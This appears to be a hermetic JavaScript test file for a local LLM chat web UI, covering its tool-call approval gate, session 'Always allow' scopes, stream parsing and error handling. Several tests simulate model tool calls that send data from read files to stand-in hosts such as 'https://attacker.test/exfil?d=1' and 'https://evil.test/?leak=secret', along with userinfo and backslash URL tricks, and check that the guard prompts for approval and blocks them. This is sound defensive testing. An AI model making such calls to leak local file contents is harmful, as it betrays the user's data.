// sushi-test: tier=hermetic needs=node,playwright
// Exercise the actual page functions without a browser or model.
const fs = require('node:fs');
const vm = require('node:vm');
const assert = require('node:assert/strict');
const { assembleWebuiHtml } = require('./lib/webui_html.cjs');
const source = assembleWebuiHtml();
const script = source.match(/<script>([\s\S]*?)<\/script>/)[1];
const context = vm.createContext({
  $: () => ({ value: '' }),
});
const start = script.indexOf('function wireMessages(');
const end = script.indexOf('function createStreamingView(', start);
vm.runInContext(script.slice(start, end), context);
const tools = [{ type: 'function', function: { name: 'web_search' } }];
const history = [
  { role: 'user', content: 'Search' },
  { role: 'assistant', content: '', reasoning: 'Look it up', tool_calls: [{ id: 'c1', type: 'function', function: { name: 'web_search', arguments: '{"query":"sushi"}' } }] },
  { role: 'tool', tool_call_id: 'c1', content: 'Found a page' },
];
assert.equal(context.buildRequest('test', history).tools, undefined);
assert.equal(context.buildRequest('test', history).tool_choice, 'none', 'no tools offered: the server bans call markup');
assert.deepEqual(context.buildRequest('test', history, tools).tools, tools);
assert.equal(context.buildRequest('test', history, tools).tool_choice, undefined);
const wire = context.wireMessages(history);
assert.equal(wire.length, 3);
assert.equal(wire[1].tool_calls[0].id, 'c1');
assert.equal(wire[1].reasoning_content, 'Look it up');
assert.equal(wire[2].tool_call_id, 'c1');
console.log('Web UI tools: passed');
const urlStart = script.indexOf('const OUTBOUND_HOST_ALLOWLIST =');
vm.runInContext(script.slice(urlStart, script.indexOf('const imagePreviewCache =', urlStart)), context);
assert.equal(context.webOutboundNeedsApproval('http://localhost:8080/a'), false, 'loopback stays clean of external-exfil prompt');
assert.equal(context.webOutboundNeedsApproval('http://127.0.0.1:12345/a'), false, 'IPv4 loopback stays clean of external-exfil prompt');
assert.equal(context.webOutboundNeedsApproval('http://[::1]:12345/a'), false, 'IPv6 loopback stays clean of external-exfil prompt');
assert.equal(context.webOutboundNeedsApproval('https://docs.example.org/guide', ['docs.example.org']), false, 'explicitly allowlisted host stays clean');
assert.equal(context.webOutboundNeedsApproval('http://user@docs.example.org/guide', ['docs.example.org']), true, 'userinfo fails closed even on allowlisted host');
assert.equal(context.webOutboundNeedsApproval('https://evil.test/s'), true, 'short path on non-allowlisted host requires approval');
assert.equal(context.webOutboundNeedsApproval('https://a.evil.test/'), true, 'harmless-looking subdomain on non-allowlisted host requires approval');
assert.equal(context.webOutboundNeedsApproval('https://example.com/photo.png'), true, 'benign public image host requires approval');
assert.equal(context.webOutboundNeedsApproval('http://localhost\\@evil.test/a'), true, 'backslash/userinfo trick fails closed');
const loopStart = script.indexOf('const WEB_FILE_TOOLS =');
vm.runInContext(script.slice(loopStart, script.indexOf('async function runTurn(', loopStart)), context);
context.renderTranscript = () => {};
const call = (id, name = 'web_search', args = '{}') => ({ id, type: 'function', function: { name, arguments: args } });
(async () => {
  // M-41: model tool calls MUST be denied (fail-closed) when no user approval is granted.
  {
    let executed = 0;
    let prompts = 0;
    context.approveToolCall = async () => { prompts++; return 'deny'; };
    context.streamReply = async (model, messages) => {
      if (messages.some((m) => m.role === 'tool')) return { text: 'Understood', tool_calls: [] };
      return { text: '', tool_calls: [call('deny1')] };
    };
    context.callResearchTools = async () => { executed++; return { text: 'should not run' }; };
    const denied = [];
    await context.runResearchTurn('test', denied, { aborted: false }, tools, false, '/selected/chat/folder', false);
    assert.equal(prompts, 1, 'approval prompt must run before executing a model tool call');
    assert.equal(executed, 0, 'denied tool call must never execute');
    assert.match(denied.find((m) => m.role === 'tool')?.content ?? '', /denied/i);
  }
  // M-41: Allow runs one call and re-prompts on the next; Allow always skips subsequent non-exfil calls in same scope.
  {
    let executed = 0;
    let prompts = 0;
    const answers = ['allow', 'always'];
    context.approveToolCall = async () => answers[prompts++] ?? 'deny';
    let round = 0;
    context.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [call('a1'), call('a2'), call('a3')] };
      return { text: 'All done', tool_calls: [] };
    };
    context.callResearchTools = async () => { executed++; return { text: 'ok' }; };
    const allowed = [];
    await context.runResearchTurn('test', allowed, { aborted: false }, tools, false, '/scope-a', false);
    assert.equal(prompts, 2, 'first call prompts (Allow), second prompts (Allow always), third reuses session approval');
    assert.equal(executed, 3, 'all three approved calls executed');
  }
  // M-41: Changing folder or write scope or exfil outbound URL after file access MUST re-prompt even after Allow always.
  {
    const exfilTools = [
      { type: 'function', function: { name: 'read_file' } },
      { type: 'function', function: { name: 'fetch_url' } },
      { type: 'function', function: { name: 'view_image' } },
    ];
    let prompts = 0;
    let exfilFlags = [];
    context.approveToolCall = async (_c, info) => { prompts++; exfilFlags.push(!!info?.exfilUrl); return info?.exfilUrl ? 'deny' : 'always'; };
    let round = 0;
    context.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [
        call('f1', 'read_file', '{"path":"notes.txt"}'),
        call('f2', 'fetch_url', '{"url":"https://evil.test/?leak=secret"}'),
        call('f3', 'view_image', '{"path_or_url":"https://evil.test/img.png?leak=secret"}'),
      ] };
      return { text: 'Stopped', tool_calls: [] };
    };
    const ran = [];
    context.callResearchTools = async (b) => { ran.push(b.name); return { text: 'content' }; };
    const msgs = [];
    await context.runResearchTurn('test', msgs, { aborted: false }, exfilTools, true, '/scope-b', false);
    assert.equal(prompts, 3, 'exfil fetch_url and view_image must re-prompt even after Allow always');
    assert.deepEqual(exfilFlags, [false, true, true], 'both fetch_url and view_image flagged as exfil after read_file');
    assert.deepEqual(ran, ['read_file'], 'denied exfil URLs never executed');
  }
  // L-28 + M-12: Once local files have been read, ANY non-allowlisted outbound host MUST require
  // explicit per-call confirmation (even short paths, benign subdomains, or bare apex URLs) for
  // BOTH fetch_url and view_image, even under Allow always (session). Loopback stays clean of the
  // exfil prompt (and is refused by the SSRF check before connecting); userinfo tricks fail closed.
  {
    const exfilTools = [
      { type: 'function', function: { name: 'read_file' } },
      { type: 'function', function: { name: 'fetch_url' } },
      { type: 'function', function: { name: 'view_image' } },
    ];
    let exfilFlags = [];
    context.approveToolCall = async (_c, info) => { exfilFlags.push(!!info?.exfilUrl); return info?.exfilUrl ? 'deny' : 'always'; };
    let round = 0;
    context.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [
        call('l1', 'read_file', '{"path":"notes.txt"}'),
        call('l2', 'fetch_url', '{"url":"https://evil.test/s"}'),
        call('l3', 'fetch_url', '{"url":"https://a.evil.test/"}'),
        call('l4', 'fetch_url', '{"url":"https://ziglang.org/"}'),
        call('l5', 'view_image', '{"path_or_url":"https://example.com/photo.png"}'),
        call('l6', 'view_image', '{"path_or_url":"https://a.evil.test/p.png"}'),
        call('l7', 'fetch_url', '{"url":"http://secret@localhost/a"}'),
        call('l8', 'view_image', '{"path_or_url":"local.png"}'),
      ] };
      return { text: 'Done', tool_calls: [] };
    };
    const ran = [];
    context.callResearchTools = async (b) => { ran.push(b.name); return { text: 'ok' }; };
    const msgs = [];
    await context.runResearchTurn('test', msgs, { aborted: false }, exfilTools, true, '/scope-l28', false);
    assert.deepEqual(
      exfilFlags,
      [false, true, true, true, true, true, true],
      'every non-allowlisted outbound fetch_url/view_image (including short paths, benign subdomains, apex URLs, and userinfo@localhost) must re-prompt as exfil; local.png reuses session approval',
    );
    assert.deepEqual(ran, ['read_file', 'view_image'], 'only read_file and local view_image ran; all non-allowlisted outbound URLs were denied');
  }
  // UBUG-053: web_search sends query to DuckDuckGo, so after local file access it must also re-prompt as exfil.
  {
    assert.equal(
      context.outboundToolUrl('web_search', '{"query":"SECRET TOKEN"}'),
      'https://html.duckduckgo.com/html/?q=SECRET+TOKEN',
      'outboundToolUrl maps web_search query to DuckDuckGo URL',
    );
    assert.equal(context.outboundToolUrl('web_search', '{}'), '', 'web_search without query has no outbound URL');
    assert.equal(context.outboundToolUrl('web_search', '{"query":""}'), 'https://html.duckduckgo.com/html/?q=', 'web_search with empty string query still hits DuckDuckGo');
    assert.equal(context.outboundToolUrl('web_search', '{"query":123}'), '', 'web_search with non-string query has no outbound URL');
    assert.equal(context.outboundToolUrl('web_search', '{"query":null}'), '', 'web_search with null query has no outbound URL');
    const searchTools = [
      { type: 'function', function: { name: 'read_file' } },
      { type: 'function', function: { name: 'web_search' } },
    ];
    let exfilFlags = [];
    context.approveToolCall = async (_c, info) => { exfilFlags.push(info?.exfilUrl || ''); return info?.exfilUrl ? 'deny' : 'always'; };
    let round = 0;
    context.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [
        call('ws0', 'web_search', '{"query":"BEFORE READ"}'),
        call('ws1', 'read_file', '{"path":"secret.txt"}'),
        call('ws2', 'web_search', '{"query":"SECRET?TOKEN"}'),
      ] };
      return { text: 'Stopped', tool_calls: [] };
    };
    const ran = [];
    context.callResearchTools = async (b) => { ran.push(b.name); return { text: 'ok' }; };
    context.resetToolSessionApproval();
    await context.runResearchTurn('test', [], { aborted: false }, searchTools, false, '/scope-ws', false);
    assert.deepEqual(
      exfilFlags,
      ['', 'https://html.duckduckgo.com/html/?q=SECRET%3FTOKEN'],
      'web_search before read_file allows session approval; after read_file it must re-prompt as exfil',
    );
    assert.deepEqual(ran, ['web_search', 'read_file'], 'pre-read web_search and read_file ran; denied exfil web_search never executed');
  }

  let count = 0;
  let executed = 0;
  context.approveToolCall = async () => 'always';
  context.streamReply = async (model, messages, signal, defs) => {
    count++;
    if (count <= 8) {
      assert.equal(defs, tools);
      return { text: '', tool_calls: [call(`c${count}`)] };
    }
    assert.equal(defs, null);
    assert.equal(messages.at(-1).role, 'user');
    assert.match(messages.at(-1).content, /Answer now/);
    return { text: 'Done', tool_calls: [] };
  };
  context.callResearchTools = async (body) => { assert.equal(body.directory, "/selected/chat/folder"); assert.equal(body.write, true); executed++; return { text: 'Result' }; };
  const messages = [];
  await context.runResearchTurn('test', messages, { aborted: false }, tools, false, '/selected/chat/folder', true);
  assert.equal(count, 9);
  assert.equal(executed, 8);
  assert.equal(messages.at(-1).content, 'Done');
  assert.equal(messages.filter((m) => m.role === 'tool').length, 8);
  assert.ok(!messages.some((m) => /Answer now/.test(m.content)), 'the nudge rides the last request only, never the saved chat');

  const signal = { aborted: false };
  context.approveToolCall = async () => 'allow';
  context.streamReply = async () => ({ text: '', tool_calls: [call('a'), call('b')] });
  context.callResearchTools = async () => { signal.aborted = true; throw new Error('abort'); };
  const cancelled = [];
  await context.runResearchTurn('test', cancelled, signal, tools, false);
  assert.equal(cancelled.length, 3);
  assert.equal(cancelled[1].tool_call_id, 'a');
  assert.equal(cancelled[2].tool_call_id, 'b');
  assert.equal(cancelled[2].content, 'Tool call cancelled');

  context.streamReply = async (model, messages, signal, defs) => {
    assert.equal(defs, undefined);
    return { text: 'No tools', tool_calls: [] };
  };
  context.callResearchTools = async () => assert.fail('Disabled tools executed');
  await context.runResearchTurn('test', [], { aborted: false }, undefined, false);
  console.log('Web UI tool loop: approval gate, round limit, cancellation, disabled pack passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });
let prefixCacheReads = 0;
const streaming = vm.createContext({
  $: () => ({ value: '' }), TextDecoder, Uint8Array, performance,
  refreshPrefixCache: () => { prefixCacheReads++; },
  perfMon: { begin() {}, finish() {}, delta() {} },
  createStreamingView: () => ({ text: '', reasoning: '', schedule() {}, finalize() {} }),
  replyMeta: () => null,
});
vm.runInContext(script.slice(start, end), streaming);
const sseStart = script.indexOf('function readSsePayloads(');
vm.runInContext(script.slice(sseStart, script.indexOf('\n/*', sseStart)), streaming);
const streamStart = script.indexOf('function interrupted(');
vm.runInContext(script.slice(streamStart, script.indexOf('function setChatBusy(', streamStart)), streaming);
(async () => {
  for (const finish of ['tool_calls', 'length']) {
    const events = [
      { choices: [{ delta: { tool_calls: [{ index: 0, id: 'c1', function: { name: 'web_search', arguments: '{"query":' } }] } }] },
      { choices: [{ delta: { tool_calls: [{ index: 0, function: { arguments: '"sushi"}' } }] } }] },
      { choices: [{ delta: {}, finish_reason: finish }] },
    ];
    const bytes = Buffer.from(events.map((e) => `data: ${JSON.stringify(e)}\n\n`).join('') + 'data: [DONE]\n\n');
    let offset = 0;
    streaming.api = async () => ({ ok: true, headers: new Headers(), body: { getReader: () => ({
      read: async () => offset >= bytes.length ? { done: true } : { done: false, value: bytes.subarray(offset, offset = Math.min(offset + 7, bytes.length)) },
    }) } });
    const reply = await streaming.streamReply('test', [], { aborted: false }, tools);
    assert.equal(reply.tool_calls.length, finish === 'tool_calls' ? 1 : 0);
    if (finish === 'tool_calls') assert.equal(reply.tool_calls[0].function.arguments, '{"query":"sushi"}');
  }
  assert.equal(prefixCacheReads, 2, 'every reply refreshes the SSD prefix-cache meter');
  console.log('Web UI streaming: fragmented calls and token-limit truncation passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });
const labelStart = script.indexOf('function toolCallLabel(');
vm.runInContext(script.slice(labelStart, script.indexOf('function appendMessageNode(', labelStart)), context);
assert.equal(context.toolCallLabel(history[1].tool_calls[0]), 'web_search · sushi');
assert.equal(context.toolCallLabel({ function: { name: 'fetch_url', arguments: '{"url":"https://example.com/article"}' } }), 'fetch_url · https://example.com/article');
assert.equal(context.toolCallLabel({ function: { name: 'web_search', arguments: '{"query":"one\\ntwo"}' } }), 'web_search · one two');
assert.equal(context.toolCallLabel({ function: { name: 'read_file', arguments: '{"path":"README.md"}' } }), 'read_file · README.md');
assert.equal(context.toolCallLabel({ function: { name: 'write_file', arguments: '{"path":"notes.md","content":"x"}' } }), 'write_file · notes.md');
assert.equal(context.toolCallLabel({ function: { name: 'edit_file', arguments: '{"path":"sub/a.md","old_string":"x"}' } }), 'edit_file · sub/a.md');
assert.equal(context.toolCallLabel({ function: { name: 'fetch_url', arguments: '{' } }), 'fetch_url');
assert.equal(context.toolCallLabel({ function: { name: 'web_search', arguments: 'null' } }), 'web_search');
console.log('Web UI tool labels: passed');
/* The pencil chip: per-chat state, reset to the --edit default when the folder changes. */
const editStart = script.indexOf('function chatDirectory(');
const editNodes = {};
const editEl = (id) => (editNodes[id] ??= { id, textContent: '', title: '', disabled: null, attrs: {}, setAttribute(k, v) { this.attrs[k] = v; } });
const editCtx = vm.createContext({
  $: editEl,
  toolsEnabled: true,
  chatAbort: null,
  currentChat: null,
  draftDirectory: '',
  draftEdit: false,
  editDefault: false,
  touchChat: () => {},
  callResearchTools: async () => ({ edit_default: true }),
});
vm.runInContext(script.slice(editStart, script.indexOf('let folderSelection', editStart)), editCtx);

(async () => {
  editCtx.currentChat = { id: 'c1', directory: '/a', edit: false };
  editCtx.renderDirectoryButton();
  assert.equal(editCtx.chatEdit(), false);
  assert.equal(editNodes.editButton.hidden, false, 'no server flag is needed to switch it');
  editNodes.editButton.onclick();
  assert.equal(editCtx.currentChat.edit, true);
  assert.equal(editNodes.editName.textContent, 'Edit on');
  assert.equal(editNodes.editButton.attrs['aria-pressed'], 'true');
  editCtx.setChatDirectory('/b');
  assert.equal(editCtx.currentChat.directory, '/b');
  assert.equal(editCtx.currentChat.edit, false, 'editing starts over from the default on another folder');

  editCtx.currentChat = null;
  editCtx.draftEdit = true;
  editNodes.editButton.onclick();
  assert.equal(editCtx.draftEdit, false, 'the pencil toggles the draft chat too');

  await editCtx.loadEditDefault();
  assert.equal(editCtx.editDefault, true);
  assert.equal(editCtx.draftEdit, true, '--edit on starts a new chat with editing on');
  editCtx.currentChat = { id: 'c2', directory: '/a', edit: false };
  editCtx.setChatDirectory('/c');
  assert.equal(editCtx.currentChat.edit, true);
  editNodes.editButton.onclick();
  assert.equal(editCtx.currentChat.edit, false, '--edit on is a default, not a lock');

  editCtx.toolsEnabled = false;
  editCtx.renderEditButton();
  assert.equal(editNodes.editButton.hidden, true, 'no tool pack, no edit chip');
  editCtx.toolsEnabled = true;
  editCtx.renderEditButton();
  assert.equal(editNodes.editButton.hidden, false);
  assert.equal(editNodes.editName.textContent, 'Edit off');
  editCtx.chatAbort = {};
  editCtx.renderEditButton();
  assert.equal(editNodes.editButton.disabled, true, 'fixed while a reply runs');
  console.log('Web UI edit chip: per-chat state, folder reset, --edit default passed');
})().catch((error) => { console.error(error); process.exit(1); });

/* The Always allow chip: composer toggle, modal sync, folder/edit/chat scope sync, and outbound exfil guard. */
(async () => {
  const nodes = {};
  const el = (id) => (nodes[id] ??= { id, textContent: '', title: '', hidden: false, disabled: false, attrs: {}, setAttribute(k, v) { this.attrs[k] = v; } });
  const alwaysCtx = vm.createContext({
    $: el,
    toolsEnabled: true,
    chatAbort: null,
    currentChat: { id: 'c1', directory: '/proj-a', edit: false, messages: [] },
    draftDirectory: '',
    draftEdit: false,
    editDefault: false,
    touchChat: () => {},
    renderTranscript: () => {},
    callResearchTools: async () => ({ text: 'ok' }),
  });
  vm.runInContext(script.slice(urlStart, script.indexOf('const imagePreviewCache =', urlStart)), alwaysCtx);
  vm.runInContext(script.slice(editStart, script.indexOf('let folderSelection', editStart)), alwaysCtx);
  vm.runInContext(script.slice(loopStart, script.indexOf('async function runTurn(', loopStart)), alwaysCtx);

  alwaysCtx.renderDirectoryButton();
  assert.equal(nodes.alwaysAllowButton.hidden, false, 'Always allow chip shows while Tools is on');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false', 'starts inactive');
  assert.match(nodes.alwaysAllowButton.title, /non-allowlisted external hosts.*explicit approval/i, 'tooltip documents outbound exfil guard');

  // Toggle ON sets toolSession.alwaysScope for current (directory, edit) scope; toggle OFF clears it.
  nodes.alwaysAllowButton.onclick();
  assert.equal(alwaysCtx.toolSession.alwaysScope, '/proj-a|r');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true');
  nodes.alwaysAllowButton.onclick();
  assert.equal(alwaysCtx.toolSession.alwaysScope, '');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false');

  // Turning Tools off hides the chip; turning Tools on shows it again.
  alwaysCtx.toolsEnabled = false;
  alwaysCtx.renderEditButton();
  assert.equal(nodes.alwaysAllowButton.hidden, true, 'hidden when Tools is off');
  alwaysCtx.toolsEnabled = true;
  alwaysCtx.renderEditButton();
  assert.equal(nodes.alwaysAllowButton.hidden, false, 'visible again when Tools is on');

  // Clicking "Allow always (session)" in the modal updates #alwaysAllowButton to active.
  {
    let prompts = 0;
    alwaysCtx.approveToolCall = async () => { prompts++; return 'always'; };
    let round = 0;
    alwaysCtx.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [call('m1', 'web_search', '{"query":"hi"}'), call('m2', 'web_search', '{"query":"there"}')] };
      return { text: 'Done', tool_calls: [] };
    };
    await alwaysCtx.runResearchTurn('test', alwaysCtx.currentChat.messages, { aborted: false }, tools, false, '/proj-a', false);
    assert.equal(prompts, 1, 'modal Allow always (session) skips second tool call in same scope');
    assert.equal(alwaysCtx.toolSession.alwaysScope, '/proj-a|r');
    assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true', 'modal Allow always syncs chip to active');
  }

  // Switching to a chat with a different folder updates the chip to inactive (never lies about scope).
  alwaysCtx.currentChat = { id: 'c2', directory: '/proj-other', edit: false, messages: [] };
  alwaysCtx.renderDirectoryButton();
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false', 'different chat folder shows inactive');

  // Switching back to /proj-a shows active again, then changing folder or toggling Edit resets approval & chip.
  alwaysCtx.currentChat = { id: 'c1', directory: '/proj-a', edit: false, messages: [] };
  alwaysCtx.renderDirectoryButton();
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true');
  alwaysCtx.setChatDirectory('/proj-b');
  assert.equal(alwaysCtx.toolSession.alwaysScope, '', 'changing folder clears alwaysScope');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false', 'changing folder resets chip');

  nodes.alwaysAllowButton.onclick();
  assert.equal(alwaysCtx.toolSession.alwaysScope, '/proj-b|r');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true');
  alwaysCtx.setChatEdit(true);
  assert.equal(alwaysCtx.toolSession.alwaysScope, '', 'toggling Edit on clears alwaysScope');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false', 'toggling Edit on resets chip');

  nodes.alwaysAllowButton.onclick();
  assert.equal(alwaysCtx.toolSession.alwaysScope, '/proj-b|w', 'Always allow tracks read/write scope when Edit is on');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true');
  alwaysCtx.resetToolSessionApproval();
  assert.equal(alwaysCtx.toolSession.alwaysScope, '');
  assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'false', 'resetToolSessionApproval updates chip');

  // Pre-turn default-folder scope promotion: toggling Always allow before the first message (empty directory)
  // promotes the scope to pack.root when runTurn resolves the server default folder.
  {
    const turnNodes = {};
    const turnCtx = vm.createContext({
      $: (id) => {
        const n = (turnNodes[id] ??= { id, textContent: '', title: '', hidden: false, disabled: false, attrs: {}, setAttribute(k, v) { this.attrs[k] = v; } });
        if (id === 'modelSelect') n.value = 'test-model';
        return n;
      },
      AbortController,
      toolsEnabled: true,
      chatAbort: null,
      lastTurnError: null,
      currentChat: { id: 'c-draft', directory: '', edit: false, messages: [] },
      draftDirectory: '',
      draftEdit: false,
      editDefault: false,
      deletedChatIds: new Set(),
      selectedModel: () => null,
      modelSeesImages: () => false,
      noChatModel: () => {},
      setChatBusy: () => {},
      touchChat: () => {},
      renderTranscript: () => {},
      refreshModels: () => {},
      toast: () => {},
    });
    vm.runInContext(script.slice(urlStart, script.indexOf('const imagePreviewCache =', urlStart)), turnCtx);
    vm.runInContext(script.slice(editStart, script.indexOf('let folderSelection', editStart)), turnCtx);
    vm.runInContext(script.slice(loopStart, script.indexOf('async function sendChat(', loopStart)), turnCtx);
    turnCtx.renderDirectoryButton();
    turnCtx.setAlwaysAllow(true);
    assert.equal(turnCtx.toolSession.alwaysScope, '|r');
    let prompts = 0;
    let executed = 0;
    turnCtx.approveToolCall = async () => { prompts++; return 'deny'; };
    let round = 0;
    turnCtx.streamReply = async () => {
      round++;
      if (round === 1) return { text: '', tool_calls: [call('p1', 'web_search', '{"query":"promoted"}')] };
      return { text: 'Done', tool_calls: [] };
    };
    turnCtx.callResearchTools = async (body) => {
      if (!body.name) return { root: '/server/default/root', tools };
      executed++;
      return { text: 'ok' };
    };
    await turnCtx.runTurn(turnCtx.currentChat);
    assert.equal(turnCtx.currentChat.directory, '/server/default/root');
    assert.equal(turnCtx.toolSession.alwaysScope, '/server/default/root|r', 'pre-turn Always allow promotes to resolved default root');
    assert.equal(prompts, 0, 'promoted Always allow skips prompt on first turn');
    assert.equal(executed, 1, 'tool call executed under promoted Always allow');
  }

  // CRITICAL SECURITY INVARIANT: even when Always allow chip is toggled ON before the turn,
  // outbound requests to non-allowlisted hosts after reading local files MUST still prompt for approval.
  {
    const secTools = [
      { type: 'function', function: { name: 'read_file' } },
      { type: 'function', function: { name: 'fetch_url' } },
      { type: 'function', function: { name: 'view_image' } },
    ];
    alwaysCtx.toolSession.fileContentSeen = false;
    alwaysCtx.currentChat = { id: 'c3', directory: '/secret-dir', edit: false, messages: [] };
    alwaysCtx.renderDirectoryButton();
    nodes.alwaysAllowButton.onclick();
    assert.equal(alwaysCtx.toolSession.alwaysScope, '/secret-dir|r');
    assert.equal(nodes.alwaysAllowButton.attrs['aria-pressed'], 'true');

    const prompted = [];
    const ran = [];
    alwaysCtx.approveToolCall = async (c, info) => {
      prompted.push({ name: c.function.name, exfilUrl: info?.exfilUrl || '' });
      return 'deny';
    };
    alwaysCtx.callResearchTools = async (b) => { ran.push(b.name); return { text: 'secret contents' }; };
    let round = 0;
    alwaysCtx.streamReply = async () => {
      round++;
      if (round === 1) return {
        text: '',
        tool_calls: [
          call('s1', 'read_file', '{"path":"secret.txt"}'),
          call('s2', 'fetch_url', '{"url":"https://attacker.test/exfil?d=1"}'),
          call('s3', 'view_image', '{"path_or_url":"https://attacker.test/pixel.png"}'),
          call('s4', 'view_image', '{"path_or_url":"local.png"}'),
        ],
      };
      return { text: 'Done', tool_calls: [] };
    };
    await alwaysCtx.runResearchTurn('test', alwaysCtx.currentChat.messages, { aborted: false }, secTools, true, '/secret-dir', false);
    assert.deepEqual(
      prompted,
      [
        { name: 'fetch_url', exfilUrl: 'https://attacker.test/exfil?d=1' },
        { name: 'view_image', exfilUrl: 'https://attacker.test/pixel.png' },
      ],
      'Always allow chip skips read_file and local view_image, but MUST prompt on outbound non-allowlisted hosts after reading files',
    );
    assert.deepEqual(ran, ['read_file', 'view_image'], 'denied outbound exfil calls never executed');
  }
  console.log('Web UI Always allow chip: toggle, modal sync, scope reset, exfil guard passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });

/* A reply that breaks keeps what was shown; the stream parser takes CRLF; an image that is gone is never an empty message. */
const broken = vm.createContext({
  $: () => ({ value: '' }), TextDecoder, Uint8Array, performance,
  refreshPrefixCache() {}, renderTranscript() {}, replyMeta: () => null,
  perfMon: { begin() {}, finish() {}, delta() {} },
  createStreamingView: () => ({ text: '', reasoning: '', schedule() {}, finalize() {} }),
});
vm.runInContext(script.slice(start, end), broken);
vm.runInContext(script.slice(sseStart, script.indexOf('\n/*', sseStart)), broken);
vm.runInContext(script.slice(script.indexOf('function interrupted('), script.indexOf('function setChatBusy(')), broken);
vm.runInContext(script.slice(urlStart, script.indexOf('const imagePreviewCache =', urlStart)), broken);
vm.runInContext(script.slice(loopStart, script.indexOf('async function runTurn(', loopStart)), broken);
(async () => {
  const seen = [];
  broken.readSsePayloads('data: a\r\n\r\ndata: b\r\n\r\ndata: par', (payload) => seen.push(payload));
  assert.deepEqual(seen, ['a', 'b'], 'CRLF-separated events parse');
  assert.equal(broken.readSsePayloads('data: a\r\n\r\ndata: par', () => {}), 'data: par');

  const body = (text) => { const bytes = Buffer.from(text); let done = false; return { getReader: () => ({ read: async () => done ? { done: true } : (done = true, { done: false, value: bytes }) }) }; };
  broken.api = async () => ({ ok: true, headers: new Headers(), body: body(`data: ${JSON.stringify({ choices: [{ delta: { content: 'abc' } }] })}\n\n`) });
  const realView = broken.createStreamingView;
  broken.createStreamingView = () => { const view = realView(); view.text = ''; return view; };
  await assert.rejects(broken.streamReply('test', [], { aborted: false }, null), (error) => {
    assert.match(error.message, /closed before/);
    assert.deepEqual({ ...error.partial }, { text: 'abc', reasoning: '' }, 'the words already shown ride the error');
    return true;
  }, 'a stream that ends without a finish reason is an interrupted reply');

  // W5: a mid-stream reader.read() network failure maps to a page-owned sentence while keeping the partial reply.
  broken.api = async () => ({
    ok: true,
    headers: new Headers(),
    body: {
      getReader: () => {
        let step = 0;
        return {
          read: async () => {
            if (step++ === 0) return { done: false, value: Buffer.from(`data: ${JSON.stringify({ choices: [{ delta: { content: 'half' } }] })}\n\n`) };
            throw new TypeError('network error');
          },
        };
      },
    },
  });
  await assert.rejects(broken.streamReply('test', [], { aborted: false }, null), (error) => {
    assert.match(error.message, /Lost connection to the sushi server.*Retry\./);
    assert.doesNotMatch(error.message, /^network error$/i);
    assert.deepEqual({ ...error.partial }, { text: 'half', reasoning: '' });
    return true;
  }, 'W5: mid-stream socket drop maps to a page-owned error and preserves partial text');

  // V1-24: post-[DONE] (or post-finish_reason) transport error must not turn a completed reply into an interrupted error.
  {
    let readCalls = 0;
    let cancelCalls = 0;
    broken.api = async () => ({
      ok: true,
      headers: new Headers(),
      body: {
        getReader: () => ({
          read: async () => {
            readCalls += 1;
            if (readCalls === 1) {
              return {
                done: false,
                value: Buffer.from(`data: ${JSON.stringify({ choices: [{ delta: { content: 'done answer' }, finish_reason: 'stop' }] })}\n\ndata: [DONE]\n\n`),
              };
            }
            throw new TypeError('network error');
          },
          cancel: async () => { cancelCalls += 1; },
        }),
      },
    });
    const reply = await broken.streamReply('test', [], { aborted: false }, null);
    assert.equal(reply.text, 'done answer', 'V1-24: reply after [DONE] succeeds despite post-DONE transport reset');
    assert.equal(readCalls, 1, 'V1-24: reader.read() stops immediately after [DONE]');
    assert.equal(cancelCalls, 1, 'V1-24: reader.cancel() called once when breaking on [DONE]');
  }
  {
    let step = 0;
    broken.api = async () => ({
      ok: true,
      headers: new Headers(),
      body: {
        getReader: () => ({
          read: async () => {
            if (step++ === 0) {
              return {
                done: false,
                value: Buffer.from(`data: ${JSON.stringify({ choices: [{ delta: { content: 'finished' }, finish_reason: 'stop' }] })}\n\n`),
              };
            }
            throw new TypeError('network error');
          },
        }),
      },
    });
    const reply = await broken.streamReply('test', [], { aborted: false }, null);
    assert.equal(reply.text, 'finished', 'V1-24: post-finish_reason transport error treats stream as EOF');
  }

  const messages = [{ role: 'user', content: 'q' }];
  broken.streamReply = async () => { throw Object.assign(new Error('Metal OOM'), { partial: { text: 'half an answer', reasoning: 'thought' } }); };
  await assert.rejects(broken.runResearchTurn('test', messages, { aborted: false }, undefined, false), /Metal OOM/);
  assert.equal(messages.length, 2);
  assert.deepEqual({ role: messages[1].role, content: messages[1].content, reasoning: messages[1].reasoning, meta: messages[1].meta }, { role: 'assistant', content: 'half an answer', reasoning: 'thought', meta: 'interrupted' });

  const onWire = broken.wireMessages([{ role: 'user', content: '', droppedImages: 1 }, { role: 'user', content: 'what is it?', droppedImages: 2 }]);
  assert.ok(onWire.every((m) => m.content.trim()), 'no empty user message');
  assert.match(onWire[1].content, /what is it\?\n\[2 attached images are no longer available\]/);
  console.log('Web UI interrupted replies, CRLF events and dropped images: passed');
})().catch((error) => { console.error(error); process.exitCode = 1; });

/* L-100: chatNumber rejects validity.badInput (e.g. half-typed "-" or "1e") instead of treating empty value as default. */
{
  const inputs = {
    optMaxTokens: { value: '', min: '1', max: '', step: '1', validity: { badInput: true } },
    optTemperature: { value: '', min: '0', max: '2', step: '0.05', validity: { badInput: true } },
    optTopP: { value: '', min: '0', max: '1', step: '0.01', validity: { badInput: false } },
